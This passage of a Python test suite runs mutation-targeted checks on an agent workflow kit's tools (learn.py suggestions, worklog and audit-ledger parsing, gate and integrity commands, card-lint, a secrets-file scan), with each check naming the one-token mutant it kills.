    # kills learn.py:159 row 117 (most_common(8) -> most_common(9): six hidden .hermes paths push c.py into the first three)
    check("learn.py: the eight most touched paths are taken BEFORE .hermes/ is filtered out -> six .hermes paths at 7 mentions plus a.py/b.py at 6 give two hot files, c.py is never named (a most_common(9) names it)",
          rc == 0 and last(out) == "LEARN SUGGEST 2" and "hot-file | a.py touched in 6 worklog entries" in out
          and "hot-file | b.py touched in 6 worklog entries" in out and "c.py" not in out, out)

    # ================= learn.py: family scan (which lines, how many cited) =================
    d = fx("d2_defer")
    put(d, ".hermes/plans/WORKLOG.md", "\n".join(["- Deferred: a", "- Deferred: b", "- deferred: c"]) + "\n")
    put(d, ".hermes/plans/QUESTIONS.md", "- Deferred: z\n")
    rc, out = lrn(d)
    # kills learn.py:57 row 9 (the e.g. slice [:3] -> [:4]) and :48 row 103 (enumerate start 1 -> 2: every cited line moves)
    check("learn.py: a recurring family cites the first three hits with their real line numbers -> '4 hits, e.g. WORKLOG.md:1, WORKLOG.md:2, WORKLOG.md:3' and no QUESTIONS.md (a [:4] slice lists the fourth, a shifted enumerate cites 2,3,4)",
          rc == 0 and last(out) == "LEARN SUGGEST 1" and "recurring-deferral | 4 hits, e.g. WORKLOG.md:1, WORKLOG.md:2, WORKLOG.md:3 |" in out
          and "QUESTIONS.md" not in out, out)

    a = fx("d2_txt_scan")
    put(a, "tools/kit.env", "FAIL_REGEX=(?m)^FAILED \n")
    for n in ("g1", "g2", "g3"):
        put(a, ".hermes/plans/gate_output/" + n + ".txt", "$ x\nFAILED (failures=1)\nthe build timed out\n")
    rc_a, o_a = lrn(a)
    b = fx("d2_md_prose")
    put(b, ".hermes/plans/WORKLOG.md", "\n".join(["we deferred it", "we deferred it again", "deferred once more"]) + "\n")
    rc_b, o_b = lrn(b)
    # kills learn.py:49 row 34 (the suffix test == -> !=: .txt drops to marker lines only, .md prose starts being scanned)
    check("learn.py: every line of a red run file (`$ ` header + FAIL_REGEX) is scanned while a register .md only gives its #/|/-/* lines -> three 'timed out' lines fire recurring-timeout and three undashed 'deferred' prose lines stay silent (a flipped suffix test keeps both quiet / makes them fire)",
          rc_a == 0 and "recurring-timeout | 3 hits, e.g. g1.txt:3, g2.txt:3, g3.txt:3" in o_a
          and rc_b == 0 and "recurring-deferral" not in o_b, o_a + o_b)

    # S-124 (PLAN 57): kills learn.py without the fail/ read (2 hits per file read from 1 file = 2 hits, silent), without the content twin (6 hits, not 4), through rglob (6 hits)
    a = fx("d2_fail")
    put(a, "tools/kit.env", "FAIL_REGEX=(?m)^FAILED \n")
    run1 = "$ x\nFAILED (failures=1)\nthe build timed out\nthe step timed out\n"
    run2 = "$ x\nFAILED (failures=2)\nthe build timed out\nthe step timed out\n"
    put(a, ".hermes/plans/gate_output/g.txt", run2)
    put(a, ".hermes/plans/gate_output/fail/g.20261207T010101.txt", run1)
    put(a, ".hermes/plans/gate_output/fail/g.20261207T010102.txt", run2)
    rc_f, o_f = lrn(a)
    check("learn.py: a red g.txt and two red copies in gate_output/fail/ (the newest equal to g.txt) are TWO runs -> recurring-timeout `4 hits` (copies not read: 2 hits, silent; no content twin or an rglob: 6 hits)",
          rc_f == 0 and "recurring-timeout | 4 hits, e.g. " in o_f and "6 hits" not in o_f, o_f)

    # ================= learn.py: --write =================
    a = fx("d2_write1")
    put(a, ".hermes/plans/WORKLOG.md", "\n".join(["- Deferred: a", "- Deferred: b", "- Deferred: c"]) + "\n")
    rc_a, o_a = lrn(a, "--write")
    f = a / ".hermes/plans/LEARN_latest.md"
    txt = f.read_text(encoding="utf-8") if f.is_file() else ""
    b = fx("d2_write0")
    put(b, ".hermes/plans/WORKLOG.md", "clean\n")
    rc_b, o_b = lrn(b, "--write")
    f0 = b / ".hermes/plans/LEARN_latest.md"
    txt0 = f0.read_text(encoding="utf-8") if f0.is_file() else ""
    # kills learn.py:185 row 35 (out and X or Y -> out or X: the list itself lands in the file) and row 0 (or -> and: a non-empty run ends the file with LEARN OK)
    check("learn.py: --write ends LEARN_latest.md with 'LEARN SUGGEST 1' when it wrote one suggestion and with 'LEARN OK' when it wrote none (a `out or ...` prints the suggestion list itself, or 'LEARN SUGGEST 0' in the empty file)",
          rc_a == 0 and f.is_file() and txt.strip().splitlines()[-1] == "LEARN SUGGEST 1" and "- LEARN SUGGEST recurring-deferral | 3 hits" in txt
          and rc_b == 0 and f0.is_file() and txt0.strip().splitlines()[-1] == "LEARN OK", (txt[-200:], txt0[-200:]))

    # ================= learn.py: AGENTS.md steering budget =================
    a = fx("d2_agents6500")
    put(a, "AGENTS.md", "x" * 6500)
    rc_a, o_a = lrn(a)
    b = fx("d2_agents6501")
    put(b, "AGENTS.md", "x" * 6501)
    rc_b, o_b = lrn(b)
    # kills learn.py:178 row 18 (> 6500 -> > 6501: the 6501 case goes silent)
    check("learn.py: steering-sprawl needs AGENTS.md over 6500 chars -> exactly 6500 is silent and 6501 fires with 'AGENTS.md is 6501 chars (> 6500)' (a > 6501 test leaves the 6501 case silent)",
          rc_a == 0 and "steering-sprawl" not in o_a and rc_b == 0 and "steering-sprawl | AGENTS.md is 6501 chars (> 6500)" in o_b, o_a + o_b)

    # ================= learn.py: WORKLOG parsing =================
    def rows(pairs):
        return "\n".join("## 2026-11-03T10:%02d:00+02:00 | %s | %s" % (i, cid, st) for i, (cid, st) in enumerate(pairs)) + "\n"

    a = fx("d2_hf2")
    put(a, ".hermes/plans/WORKLOG.md", rows([("T-001", "FAIL"), ("T-002", "FAIL")] + [("T-00%d" % i, "PASS") for i in range(3, 11)]))
    rc_a, o_a = lrn(a)
    b = fx("d2_hf3")
    put(b, ".hermes/plans/WORKLOG.md", rows([("T-001", "FAIL"), ("T-002", "FAIL"), ("T-003", "FAIL")] + [("T-00%d" % i, "PASS") for i in range(4, 11)]))
    rc_b, o_b = lrn(b)
    # kills learn.py:92 row 52 (sum(1 for ...) -> sum(2 for ...): 2 of 10 read as 4) and :93 row 61 (fails * 5 -> * 6: 2 of 10 passes 2*6 > 10)
    check("learn.py: high-fail-rate counts each FAIL once and needs fails*5 > tot -> 2 FAIL of 10 runs is silent, 3 FAIL of 10 fires '3/10 worklog runs FAIL/STOP' (a doubled counter or a *6 multiplier fires on the first fixture)",
          rc_a == 0 and "high-fail-rate" not in o_a and "unstable-card" not in o_a
          and rc_b == 0 and "high-fail-rate | 3/10 worklog runs FAIL/STOP" in o_b, o_a + o_b)

    d = fx("d2_cardfirst")
    put(d, ".hermes/plans/WORKLOG.md", "## T-004 | 2026-11-03T10:00:00+02:00 | FAIL\n## T-004 | 2026-11-03T11:00:00+02:00 | FAIL\n")
    rc, out = lrn(d)
    # kills learn.py:76 row 106 (ln[3:] -> ln[4:]: a card-first heading loses its id), :90 row 89 (bad[0][1] -> bad[0][2]: IndexError) and :71 row 10 (enumerate start 1 -> 2: the cited line moves)
    check("learn.py: a WORKLOG heading written card-first ('## T-004 | date | FAIL') is read like any other -> unstable-card citing WORKLOG.md:1 with 2 of 2 runs (a ln[4:] slice loses the id, an index 2 raises, a start of 2 cites line 2)",
          rc == 0 and last(out) == "LEARN SUGGEST 1" and "unstable-card | T-004: 2 FAIL/STOP of 2 runs, WORKLOG.md:1" in out
          and "third-fail" not in out and "Traceback" not in out, out)

    d = fx("d2_noid")
    put(d, ".hermes/plans/WORKLOG.md", "## 2026-11-03 | FAIL | note\n")
    rc, out = lrn(d)
    # kills learn.py:79 row 77 (st and cid -> or: a heading with no card id is recorded under None and the replace search raises)
    check("learn.py: a heading with a status but no card id is ignored -> LEARN OK and no Traceback (an `or` there records id None and dies in re.escape on the next loop)",
          rc == 0 and last(out) == "LEARN OK" and "unstable-card" not in out and "Traceback" not in out, out)

    d = fx("d2_indent")
    put(d, ".hermes/plans/WORKLOG.md", " ## 2026-11-03T10:00:00+02:00 | T-008 | FAIL\n ## 2026-11-03T11:00:00+02:00 | T-008 | FAIL\n")
    rc, out = lrn(d)
    # kills learn.py:75 row 45 (and -> or: an indented row holding a pipe is read as a heading)
    check("learn.py: only a line that STARTS with '## ' and holds a pipe is a WORKLOG heading -> two indented FAIL rows stay unread (LEARN OK; an `or` reads them as two runs of T-008 and fires unstable-card)",
          rc == 0 and last(out) == "LEARN OK" and "unstable-card" not in out and "Traceback" not in out, out)

    d = fx("d2_empty")
    put(d, ".hermes/plans/WORKLOG.md", "## 2026-11-03T10:00:00+02:00 | T-001 | PASS\n- Files: none\n")
    rc, out = lrn(d)
    # kills learn.py:71 row 10 (enumerate start 1 -> 2: the citation moves to line 3)
    check("learn.py: empty-pass cites the `- Files:` line that follows the PASS -> 'T-001 PASS lists no changed file, WORKLOG.md:2' (a start of 2 cites line 3)",
          rc == 0 and "empty-pass | T-001 PASS lists no changed file, WORKLOG.md:2" in out
          and "third-fail" not in out and "Traceback" not in out, out)

    d = fx("d2_third")
    put(d, ".hermes/plans/WORKLOG.md", "\n".join(["## 2026-11-03T10:00:00+02:00 | T-009 | FAIL"] * 3) + "\n")
    rc, out = lrn(d)
    # kills learn.py:88 row 23 (bad[0][1] -> bad[0][2]: IndexError) and :71 row 10 (the cited line)
    check("learn.py: three FAIL runs of one card give third-fail (not unstable-card) citing WORKLOG.md:1 and '3 FAIL/STOP of 3 runs' (an index 2 raises, a start of 2 cites line 2)",
          rc == 0 and "third-fail | T-009: 3 FAIL/STOP of 3 runs, WORKLOG.md:1" in out and "unstable-card" not in out and "Traceback" not in out, out)

    # ================= learn.py: audit ledger =================
    d = fx("d2_led1")
    put(d, ".hermes/plans/AUDIT_LEDGER.md", "| AUD-01 | HIGH | f | e | OPEN | s\n")
    rc, out = lrn(d)
    # kills learn.py:102 row 21 (group(1) -> group(2): the message names HIGH), :99 row 102 (enumerate start: the line moves), :105 rows 101 and 111 (hi[0][2] -> hi[1][2]: IndexError on one finding)
    check("learn.py: ONE open HIGH row -> open-severe names the finding id and its real line, '1 CRIT/HIGH OPEN: AUD-01, AUDIT_LEDGER.md:1', no Traceback (indexing hi[1] raises, a severity in place of the id or a line 2 fails here)",
          rc == 0 and last(out) == "LEARN SUGGEST 1" and "open-severe | 1 CRIT/HIGH OPEN: AUD-01, AUDIT_LEDGER.md:1" in out
          and "ledger-backlog" not in out and "Traceback" not in out, out)

    d = fx("d2_led6")
    put(d, ".hermes/plans/AUDIT_LEDGER.md", "".join("| AUD-%02d | HIGH | f | e | OPEN | s\n" % i for i in range(1, 7)))
    rc, out = lrn(d)
    # kills learn.py:105 row 76 (the id slice hi[:5] -> hi[:6])
    check("learn.py: open-severe lists the first FIVE ids -> 6 CRIT/HIGH OPEN names AUD-01..AUD-05 and AUDIT_LEDGER.md:1, and AUD-06 is never named (a [:6] slice prints it)",
          rc == 0 and "open-severe | 6 CRIT/HIGH OPEN: AUD-01, AUD-02, AUD-03, AUD-04, AUD-05, AUDIT_LEDGER.md:1" in out
          and "AUD-06" not in out, out)

    d = fx("d2_crlf")
    for n in ("a", "b", "c", "d"):
        put(d, ".hermes/plans/" + n + ".md", b"x = 1" + bytes([13, 13, 10]))
    rc, out = lrn(d)
    # kills learn.py:150 row 29 (the name slice _cc[:3] -> _cc[:4])
    check("learn.py: crcrlf names the first THREE files holding CR CR LF -> four such registers report 'a.md, b.md, c.md' and never d.md (a [:4] slice prints it)",
          rc == 0 and "crcrlf | a.md, b.md, c.md hold CR CR LF line endings" in out and "d.md" not in out, out)

    # ================= findings_lint.py =================
    d = work / "d2_find"
    (d / ".hermes/plans").mkdir(parents=True, exist_ok=True)
    put(d, "bad.md", "FINDING B0 | CONFIRMED | a.py:1 | ok | `ls`\n"
                     "FINDING B1 | CONFIRMED | a.py:1 | no command here | looks wrong\n"
                     "FINDING | CONFIRMED | a.py:4 | no id in the first cell | `ls`\n")
    rc, out = sh([py, "-I", "-B", FL, "bad.md"], cwd=d)
    # kills findings_lint.py:19 row 1 (enumerate start 1 -> 2: every reported line number moves)
    check("findings_lint.py: the reported line number is the real one -> 'bad.md:2 CONFIRMED needs a backticked command' and 'bad.md:3 first cell must be ...', FINDINGS-LINT FAIL 2 (a start of 2 reports lines 3 and 4)",
          rc == 1 and "bad.md:2 CONFIRMED needs a backticked command as evidence" in out
          and "bad.md:3 first cell must be 'FINDING <id>', got 'FINDING'" in out and "FINDINGS-LINT FAIL 2" in out, out)

    # ================= review_pack.py =================
    if shutil.which("git"):
        d = work / "d2_rp"
        (d / ".hermes/plans").mkdir(parents=True, exist_ok=True)
        sh(["git", "init", "-q"], cwd=d)
        sh(["git", "config", "user.name", "Test"], cwd=d)
        sh(["git", "config", "user.email", "t@e.invalid"], cwd=d)
        put(d, "a.txt", "one\n")
        sh(["git", "add", "-A"], cwd=d)
        sh(["git", "commit", "-q", "-m", "c1"], cwd=d)
        put(d, "a.txt", "one\ntwo\n")
        sh(["git", "add", "-A"], cwd=d)
        sh(["git", "commit", "-q", "-m", "c2"], cwd=d)
        rc, out = sh([py, "-I", "-B", RP, "HEAD~1"], cwd=d)
        pack = d / ".hermes/plans/gate_output/review_pack.diff"
        txt = pack.read_text(encoding="utf-8") if pack.is_file() else ""
        # kills review_pack.py:19 row 15 (len(sys.argv) < 2 -> < 3: one ref is treated as 'no argument' and the tag lookup fails)
        check("review_pack.py: ONE argument is a fixed point, not 'no argument' -> the default pack is written with # commits, # stat and # diff holding the second commit, exit 0 (a < 3 test falls into the tag lookup, finds no tag and exits on the usage line)",
              rc == 0 and "REVIEW-PACK OK" in out and "# commits" in txt and "# stat" in txt and "+two" in txt and "Traceback" not in out, (out, txt[-200:]))
    else:
        skip("review_pack.py: one argument is a fixed point, not 'no argument'", "no git on PATH")

    # ================= worker_report.py =================
    W = new_project(work, "d2_wr")
    rc, out = sh([py, "-I", "-B", "tools/worker_report.py", "--ask", "Which", "timeout?"], cwd=W)
    qp = W / ".hermes/plans/QUESTIONS.md"
    q = qp.read_text(encoding="utf-8") if qp.is_file() else ""
    # kills worker_report.py:6 row 0 (a != --ask -> a == --ask: the text is dropped and aw.py ask exits 2); row 2 (argv[1:] -> [2:]) is equivalent while argv[1] is --ask
    check("worker_report.py: every argument after --ask reaches aw.py ask, word by word -> ASKED Q-001 and the recorded question is '> Which timeout?' (keeping only --ask drops the text and aw.py ask exits on its usage line)",
          rc == 0 and "ASKED Q-001" in out and "> Which timeout?" in q, (out, q[-200:]))


def section_gaps4(work: Path):
    """Engine behaviour that survived a one-token mutation after 2.8.3 (third series): each check fails on a named mutant."""
    print("\n-- gaps, third series: engine commands")
    G = new_project(work, "gaps4")
    plans = G / ".hermes/plans"

    def put(P, rel, data):
        (P / rel).parent.mkdir(parents=True, exist_ok=True)
        (P / rel).write_bytes(data if isinstance(data, bytes) else data.encode("utf-8"))

    def envline(txt, key, val):
        """The whole KEY= line replaced: the old one dropped, the new one last (kit.env is line based)."""
        return "\n".join([ln for ln in txt.split("\n") if not ln.startswith(key + "=")] + [key + "=" + val])

    # ---- C3-01 the gate honours FAIL_REGEX (kills S29, aw.py:197)
    put(G, "tests/boom.py", 'print("Ran 5 tests")\nprint("BOOM")\n')
    env0 = (G / "tools/kit.env").read_text(encoding="utf-8")
    put(G, "tools/kit.env", envline(envline(env0, "TEST_CMD", f"{sys.executable} -I -B tests/boom.py"), "FAIL_REGEX", "BOOM"))
    rc1, o1 = aw(G, "gate", "boom")
    put(G, "tests/boom.py", 'print("Ran 5 tests")\n')
    rc2, o2 = aw(G, "gate", "calm")
    put(G, "tools/kit.env", env0)
    check("gate honours FAIL_REGEX: a suite that exits 0 but prints BOOM -> rc=1, 'GATE FAIL' with reason failure-pattern; the same suite without BOOM -> GATE OK count=5",
          rc1 == 1 and "GATE FAIL" in o1 and "failure-pattern" in o1 and rc2 == 0 and "GATE OK count=5" in o2, (rc1, o1, rc2, o2))

    # ---- C3-02 three usage refusals keep exit 2 (kills S106, S119, S22, S25, aw.py:209/495/607)
    ra, oa = aw(G, "gate", "a", "b")
    rb, ob = aw(G, "restore")
    rc, oc = aw(G, "answer", "Q-001")
    check("RED: three usage refusals: 'gate a b' -> 2 with 'usage: aw.py gate' and no gate_output/a.txt; 'restore' with no id -> 2 with 'usage: aw.py restore'; 'answer Q-001' with no text -> 2 with 'usage: aw.py answer'",
          ra == 2 and "usage: aw.py gate" in oa and not (plans / "gate_output/a.txt").exists()
          and rb == 2 and "usage: aw.py restore" in ob
          and rc == 2 and "usage: aw.py answer" in oc, (ra, oa, rb, ob, rc, oc))

    # ---- C3-03 RED: COUNT_REGEX without a capture group is a named refusal (kills S64, aw.py:73)
    put(G, "tools/kit.env", envline(env0, "COUNT_REGEX", chr(92) + "d+ passed"))
    rc, out = aw(G, "gate", "nogroup")
    put(G, "tools/kit.env", env0)
    check("RED: COUNT_REGEX without a capture group -> exit 2, 'COUNT_REGEX needs one capture group', no Traceback",
          rc == 2 and "COUNT_REGEX needs one capture group" in out and "Traceback" not in out, (rc, out))

    # ---- C3-04 integrity: the recorded floor, the baseline version, a missing floor (kills S37, S85, S109, S96, S16; aw.py:276-311)
    I = new_project(work, "gaps4int")

    def rat(n):
        d = json.loads((I / ".aw/ratchet.json").read_text(encoding="utf-8")); d["min_tests"] = n
        put(I, ".aw/ratchet.json", json.dumps(d))

    def base(**kw):
        d = json.loads((I / ".aw/baseline.json").read_text(encoding="utf-8")); d.update(kw)
        put(I, ".aw/baseline.json", json.dumps(d))

    def rebase():
        rat(3); aw(I, "integrity", "--write-baseline", "--i-am-architect")

    aw(I, "ratchet", "--raise", "3", "--i-am-architect")
    aw(I, "integrity", "--write-baseline", "--i-am-architect")  # baseline version 2, floor 3
    rat(1); ra, oa = aw(I, "integrity")
    rb, ob = aw(I, "integrity", "--write-baseline", "--i-am-architect")
    rebase()
    rat(1); base(version=1, floor=99)
    rc, oc = aw(I, "integrity", "--write-baseline", "--i-am-architect")
    rebase()
    rat(3)
    d = json.loads((I / ".aw/baseline.json").read_text(encoding="utf-8")); d.pop("version", None); d["floor"] = 99
    put(I, ".aw/baseline.json", json.dumps(d))
    rc3, o3 = aw(I, "integrity")
    rebase()
    rat(0)
    d = json.loads((I / ".aw/baseline.json").read_text(encoding="utf-8")); d.pop("floor", None); d["version"] = 2
    put(I, ".aw/baseline.json", json.dumps(d))
    rc4, o4 = aw(I, "integrity")
    rebase()
    check("integrity: a v2 baseline keeps its recorded floor 3 when the ratchet drops to 1 (RATCHET-LOWERED); the rewrite warns 'min_tests=1 < recorded floor 3' and keeps floor=3; a v1 baseline ignores floor 99 (floor=1, no WARN); a baseline with no 'version' is legacy (no RATCHET-LOWERED, no FROZEN-CHANGED); a v2 baseline without 'floor' tolerates ratchet 0",
          ra == 1 and "RATCHET-LOWERED" in oa
          and rb == 0 and "WARN ratchet.json min_tests=1 < recorded floor 3" in ob and "floor=3" in ob
          and rc == 0 and "floor=1" in oc and "WARN ratchet" not in oc
          and rc3 == 0 and "RATCHET-LOWERED" not in o3 and "FROZEN-CHANGED" not in o3
          and rc4 == 0 and "RATCHET-LOWERED" not in o4,
          (ra, oa, rb, ob, rc, oc, rc3, o3, rc4, o4))

    # ---- C3-05 integrity prints six failures and a dots mark for more (kills S54, aw.py:307)
    N = new_project(work, "gaps4int2")

    def zfile(n):
        put(N, ".aw/checks.d/zeros.py", "".join(f'print("ZERO z{i}", 1)\n' for i in range(1, n + 1)))

    zfile(7)
    aw(N, "integrity", "--write-baseline", "--i-am-architect")
    r7, o7 = aw(N, "integrity")
    zfile(6)
    aw(N, "integrity", "--write-baseline", "--i-am-architect")
    r6, o6 = aw(N, "integrity")
    f7 = next((ln for ln in o7.splitlines() if ln.startswith("INTEGRITY FAIL")), "")
    f6 = next((ln for ln in o6.splitlines() if ln.startswith("INTEGRITY FAIL")), "")
    check("integrity: 7 failures -> the first line says 'INTEGRITY FAIL 7:', shows six (ZERO zeros.z6=1) and ends with ' ...', the indented lines still name z7; 6 failures -> 'INTEGRITY FAIL 6:' and no ' ...'",
          r7 == 1 and "INTEGRITY FAIL 7:" in f7 and "ZERO zeros.z6=1" in f7 and "z7" not in f7
          and f7.endswith(" ...") and "ZERO zeros.z7=1" in o7
          and r6 == 1 and "INTEGRITY FAIL 6:" in f6 and " ..." not in f6, (f7, f6, o7[-200:]))

    # ---- C3-06 queue-check prints six errors and a dots mark for more (kills S19, aw.py:1058)
    Q = new_project(work, "gaps4q")

    def qfile(n):
        ids = " ".join(f"T-9{i:02d}:+0" for i in range(1, n + 1))
        put(Q, ".hermes/plans/cards/QUEUE_probe.md", "# QUEUE\nChain: base=3 | " + ids + " | final=3\n")

    qfile(7)
    q7, qo7 = aw(Q, "queue-check", ".hermes/plans/cards/QUEUE_probe.md")
    qfile(6)
    q6, qo6 = aw(Q, "queue-check", ".hermes/plans/cards/QUEUE_probe.md")
    l7 = next((ln for ln in qo7.splitlines() if ln.startswith("QUEUE-CHECK FAIL")), "")
    l6 = next((ln for ln in qo6.splitlines() if ln.startswith("QUEUE-CHECK FAIL")), "")
    check("queue-check: 7 errors -> 'QUEUE-CHECK FAIL 7:' ends with ' ...' and holds exactly six '; '-separated items; 6 errors -> 'QUEUE-CHECK FAIL 6:' and no ' ...'",
          q7 == 1 and "QUEUE-CHECK FAIL 7:" in l7 and l7.count("; ") == 5 and l7.endswith(" ...")
          and q6 == 1 and "QUEUE-CHECK FAIL 6:" in l6 and " ..." not in l6, (l7, l6))

    # ---- C3-07 doctor: ledger-s8 keeps 40 characters, the CRLF list keeps 5 names (kills S26, S56, S33; aw.py:402, 1175-1200)
    D = new_project(work, "gaps4doc")
    led = D / ".hermes/plans/AUDIT_LEDGER.md"
    b0 = led.read_bytes()
    _, od0 = aw(D, "doctor")
    put(D, ".hermes/plans/AUDIT_LEDGER.md", b0 + b"\n## 9. " + b"X" * 60 + b"\n")
    _, od1 = aw(D, "doctor")
    led.write_bytes(b0)
    l0 = next((ln for ln in od0.splitlines() if "ledger-s8" in ln), "")
    l1 = next((ln for ln in od1.splitlines() if "ledger-s8" in ln), "")
    names = [".aw/c1.txt", ".aw/c2.txt", ".aw/c3.txt", ".aw/c4.txt", ".aw/c5.txt", ".aw/c6.txt"]
    for rel in names[:3]:
        put(D, rel, b"a\r\nb\r\n")
    _, od2 = aw(D, "doctor")
    for rel in names[3:]:
        put(D, rel, b"a\r\nb\r\n")
    _, od3 = aw(D, "doctor")
    for rel in names:
        (D / rel).unlink()
    e3 = next((ln for ln in od2.splitlines() if "line-endings" in ln), "")
    e6 = next((ln for ln in od3.splitlines() if "line-endings" in ln), "")
    check("doctor: ledger-s8 is OK on the pristine ledger and WARN after a '## 9.' heading, whose repr keeps 40 characters (34 X, no 35th); the CRLF list over the files it scans says '3 file(s) with CRLF' with no ' +', then '6 file(s) with CRLF' with five names and ' +1'",
          l0.startswith("DOCTOR OK ledger-s8:")
          and l1.startswith("DOCTOR WARN ledger-s8:") and "'## 9. " + "X" * 34 in l1 and l1.count("X") == 34
          and "3 file(s) with CRLF" in e3 and " +" not in e3
          and "6 file(s) with CRLF" in e6 and " +1" in e6 and sum(1 for x in names if x in e6) == 5,
          (l0, l1, e3, e6))

    # ---- C3-08 restore tells an unchanged file from a rewritten one (kills S40, aw.py:514)
    put(G, "keep/a.py", "v1\n")
    aw(G, "start", "T-081")
    aw(G, "backup", "T-081", "keep/a.py")
    ra, oa = aw(G, "restore", "T-081")
    put(G, "keep/a.py", "v2\n")
    rb, ob = aw(G, "restore", "T-081")
    check("restore: an identical file prints no 'RESTORE --write' (only 'RESTORED 1 file(s)'); a rewritten file prints 'RESTORE --write keep/a.py' and gets v1 back",
          ra == 0 and "RESTORE --write" not in oa and "RESTORED 1 file(s)" in oa
          and rb == 0 and "RESTORE --write keep/a.py" in ob and (G / "keep/a.py").read_bytes() == b"v1\n", (ra, oa, rb, ob))

    # ---- C3-09 audit: a marker of another task, a legacy plain-text marker (kills S91, S76; aw.py:362, 434)
    U = new_project(work, "gaps4aud")
    aw(U, "ratchet", "--raise", "3", "--i-am-architect")
    put(U, ".hermes/plans/cards/T-050.md", LINT_CARD_ROTE)
    aw(U, "integrity", "--write-baseline", "--i-am-architect")
    aw(U, "start", "T-051")
    ra, oa = aw(U, "audit", "T-050", env={"OWNS": "src/a.py"})
    put(U, ".aw/task-start", "T-052 extra words\n")
    rb, ob = aw(U, "audit", "T-050", env={"OWNS": "src/a.py"})
    check("audit: a marker taken for T-051 -> \"task-start is 'T-051'\" and 'OWNS UNMEASURED (task-start mismatch)'; a plain-text marker is legacy -> \"task-start is 'T-052'\" (its first word), not 'extra'",
          ra == 1 and "task-start is 'T-051'" in oa and "OWNS UNMEASURED (task-start mismatch)" in oa
          and "task-start is 'T-052'" in ob, (ra, oa, rb, ob))

    # ---- C3-10 secrets scan: a bare name in .gitignore hides a nested secret-type file (kills S93, aw.py:338)
    S = new_project(work, "gaps4sec")
    put(S, "sub/.env", "x\n")
    put(S, ".gitignore", ".env\n")
    ra, oa = aw(S, "audit")
    put(S, ".gitignore", "")
    rb, ob = aw(S, "audit")
    put(S, ".gitignore", "sub/.env\n")
    rc, oc = aw(S, "audit")
    check("secrets scan: '.env' in .gitignore -> 'WARN FILE sub/.env (secret-type name, git-ignored' and no 'NOT in .gitignore'; an empty .gitignore -> 'FILE sub/.env (secret-type name, NOT in .gitignore)'; the relative path 'sub/.env' -> the WARN again",
          "WARN FILE sub/.env (secret-type name, git-ignored" in oa and "FILE sub/.env (secret-type name, NOT in .gitignore)" not in oa
          and "FILE sub/.env (secret-type name, NOT in .gitignore)" in ob
          and "WARN FILE sub/.env (secret-type name, git-ignored" in oc and "FILE sub/.env (secret-type name, NOT in .gitignore)" not in oc,
          (ra, oa, rb, ob, rc, oc))


def section_gaps5(work: Path):
    """Card-lint, queue-check and modules behaviour that survived a one-token mutation after 2.8.3 (third series)."""
    print("\n-- gaps, third series: card-lint, queue-check, modules")
    G = new_project(work, "gaps5")
    plans = G / ".hermes/plans"

    def put(P, rel, data):
        (P / rel).parent.mkdir(parents=True, exist_ok=True)
        (P / rel).write_bytes(data if isinstance(data, bytes) else data.encode("utf-8"))

    aw(G, "ratchet", "--raise", "3", "--i-am-architect")
    R = LINT_CARD_ROTE.replace("T-050", "T-099")
    ROW2 = '| 2 | `timeout --signal=KILL 30 bash -o pipefail -c \'python3 -c "print(1)" | tail -1\'` | `1` |'
    BLK = "```bash\ncat > src/a.py <<'EOF'\nx = 1\nEOF\n```\n"
    DRY = "## DRY-RUN PROOF\n```bash\n$ bash tools/gate.sh pre-T-099\nGATE OK count=3 min=3\n$ python3 -I -B tools/aw.py integrity\nINTEGRITY OK frozen=0 metrics=0 (core=32)\n```\n"

    def lint(text, cid="T-099"):
        put(G, ".hermes/plans/cards/" + cid + ".md", pin61(text))
        return aw(G, "card-lint", cid)

    def has(out, rule, *toks):
        return any(rule in ln and all(t in ln for t in toks) for ln in out.splitlines())

    def rules(out):
        tab = {}
        for ln in out.splitlines():
            if ln.startswith("LINT "):
                p = ln.split()
                tab.setdefault(p[2], []).append(int(p[4].rstrip(":")))
        return tab

    def line_of(text, needle):
        for n, ln in enumerate(text.split("\n"), 1):
            if ln == needle:
                return n
        return 0

    # ---- C4-01: `cp` and `mv` in a step are write targets (kills S3)
    cp = R.replace(ROW2, "| 2 | `cp tmp/x.txt src/b.py` | `file exists` |")
    mv = R.replace(ROW2, "| 2 | `mv a.txt src/c.py` | `file exists` |")
    r1, o1 = lint(cp)
    r2, o2 = lint(cp.replace("- src/a.py\n", "- src/a.py\n- src/b.py\n"))
    r3, o3 = lint(mv)
    r4, o4 = lint(mv.replace("- src/a.py\n", "- src/a.py\n- src/c.py\n"))
    check("card-lint L10: `cp tmp/x.txt src/b.py` and `mv a.txt src/c.py` in a STEPS row are write targets -> L10 names src/b.py / src/c.py outside OWNS; the same rows with the target added to OWNS give no L10",
          r1 == 1 and has(o1, "L10", "src/b.py")
          and r2 == 1 and not has(o2, "L10")
          and r3 == 1 and has(o3, "L10", "src/c.py")
          and r4 == 1 and not has(o4, "L10") and "Traceback" not in o1 + o2 + o3 + o4,
          (o1, o2, o3, o4))

    # ---- C4-02: a missing section is reported at line 1, an empty one at its own heading (kills S65, S117, S53, S35)
    rt, ot = lint("# T-099 - probe\n")
    tabt = rules(ot)
    empty = R.replace("## OWNS\n- src/a.py\n", "## OWNS\n\n").replace("CHAIN: ran=3 +0 -> ran=3 (MEASURED)\n", "")
    re_, oe = lint(empty)
    tabe = rules(oe)
    own_line, gate_line = line_of(empty, "## OWNS"), line_of(empty, "## GATE")
    check("card-lint: a card holding only its title reports L07/L14/L15/L35 (and any L40) at line 1; an empty `## OWNS` and an empty `## GATE` are reported at their own heading line, the first element of `SEC.get(...)`, not at the section end",
          all(x == 1 for k in ("L07", "L14", "L15", "L35", "L40") for x in tabt.get(k, [1]))
          and set(("L07", "L14", "L15", "L35")) <= set(tabt)
          and tabe.get("L07") == [own_line] and tabe.get("L14") == [gate_line] and "Traceback" not in ot + oe,
          (tabt, tabe, own_line, gate_line))

    # ---- C4-03: a placeholder inside DRY-RUN PROOF is allowed, one after it is not (kills S4)
    inside = R.replace(DRY, "## DRY-RUN PROOF\nTODO was printed by the tool and is kept verbatim\n```text\nGATE OK count=3 min=3\n```\n")
    after = pin61(R + "## NOTES\nTODO moved out of the proof\n")
    stale = R.replace(DRY, "## DRY-RUN PROOF\nmin=9 pasted from an older gate\n```bash\n$ bash tools/gate.sh pre-T-099\nGATE OK count=3 min=3\n$ python3 -I -B tools/aw.py integrity\nINTEGRITY OK frozen=0 metrics=0 (core=32)\n```\n")
    ri, oi = lint(inside)
    ra, oa = lint(after)
    rst, ost = lint(stale)
    todo_line = line_of(after, "TODO moved out of the proof")
